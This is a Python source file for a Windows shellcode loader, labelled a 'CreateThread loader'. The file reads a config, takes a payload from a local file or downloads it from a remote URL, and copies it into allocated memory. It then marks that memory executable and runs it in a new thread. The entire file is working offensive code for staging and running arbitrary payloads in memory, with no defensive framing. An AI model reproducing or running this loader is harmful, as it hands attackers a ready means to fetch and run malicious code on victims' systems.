"""1.1 CreateThread loader (Python implementation).

Same flow as the C++ loader:
VirtualAlloc(RW) -> memmove -> VirtualProtect(RX) -> CreateThread(start = blob)
"""

import ctypes
import os
import sys
import urllib.request
from ctypes import wintypes

MEM_COMMIT = 0x1000
MEM_RESERVE = 0x2000
PAGE_READWRITE = 0x04
PAGE_EXECUTE_READ = 0x20
INFINITE = 0xFFFFFFFF

kernel32 = ctypes.WinDLL("kernel32", use_last_error=True)
kernel32.VirtualAlloc.argtypes = [wintypes.LPVOID, ctypes.c_size_t, wintypes.DWORD, wintypes.DWORD]
kernel32.VirtualAlloc.restype = wintypes.LPVOID
kernel32.VirtualProtect.argtypes = [wintypes.LPVOID, ctypes.c_size_t, wintypes.DWORD, ctypes.POINTER(wintypes.DWORD)]
kernel32.VirtualProtect.restype = wintypes.BOOL
kernel32.CreateThread.argtypes = [
    wintypes.LPVOID, ctypes.c_size_t, wintypes.LPVOID, wintypes.LPVOID,
    wintypes.DWORD, ctypes.POINTER(wintypes.DWORD),
]
kernel32.CreateThread.restype = wintypes.HANDLE
kernel32.WaitForSingleObject.argtypes = [wintypes.HANDLE, wintypes.DWORD]
kernel32.WaitForSingleObject.restype = wintypes.DWORD
kernel32.CloseHandle.argtypes = [wintypes.HANDLE]
kernel32.CloseHandle.restype = wintypes.BOOL


def find_config():
    if len(sys.argv) > 1:
        return sys.argv[1]
    here = os.path.dirname(os.path.abspath(__file__))
    for candidate in (os.path.join(here, "config.conf"), os.path.join(here, "..", "config.conf")):
        if os.path.isfile(candidate):
            return candidate
    return None


def load_config(path):
    cfg = {"type": "", "path": ""}
    with open(path, "r", encoding="utf-8") as fh:
        for line in fh:
            line = line.strip()
            if not line or line[0] in "#;":
                continue
            if "=" not in line:
                continue
            key, value = line.split("=", 1)
            key = key.strip().lower()
            value = value.strip()
            if key in cfg:
                cfg[key] = value.lower() if key == "type" else value
    return cfg


def load_payload(cfg, config_dir):
    if cfg["type"] == "local-file":
        file_path = cfg["path"]
        if not os.path.isabs(file_path):
            file_path = os.path.join(config_dir, file_path)
        with open(file_path, "rb") as fh:
            data = fh.read()
        print(f"[+] Loaded {len(data)} bytes from {file_path}")
        return data
    if cfg["type"] == "remote-url":
        with urllib.request.urlopen(cfg["path"]) as resp:
            data = resp.read()
        print(f"[+] Downloaded {len(data)} bytes from {cfg['path']}")
        return data
    raise ValueError(f"Unknown type in config: {cfg['type']}")


def main():
    config_path = find_config()
    if not config_path:
        print("[-] config.conf not found", file=sys.stderr)
        return 1
    cfg = load_config(config_path)
    payload = load_payload(cfg, os.path.dirname(os.path.abspath(config_path)))
    if not payload:
        print("[-] Empty payload", file=sys.stderr)
        return 1

    addr = kernel32.VirtualAlloc(None, len(payload), MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE)
    if not addr:
        print(f"[-] VirtualAlloc failed: {ctypes.get_last_error()}", file=sys.stderr)
        return 1

    ctypes.memmove(addr, payload, len(payload))

    old_protect = wintypes.DWORD(0)
    if not kernel32.VirtualProtect(addr, len(payload), PAGE_EXECUTE_READ, ctypes.byref(old_protect)):
        print(f"[-] VirtualProtect failed: {ctypes.get_last_error()}", file=sys.stderr)
        return 1

    thread_id = wintypes.DWORD(0)
    h_thread = kernel32.CreateThread(None, 0, addr, None, 0, ctypes.byref(thread_id))
    if not h_thread:
        print(f"[-] CreateThread failed: {ctypes.get_last_error()}", file=sys.stderr)
        return 1

    print(f"[+] Thread running at 0x{addr:x}")
    kernel32.WaitForSingleObject(h_thread, INFINITE)
    kernel32.CloseHandle(h_thread)
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
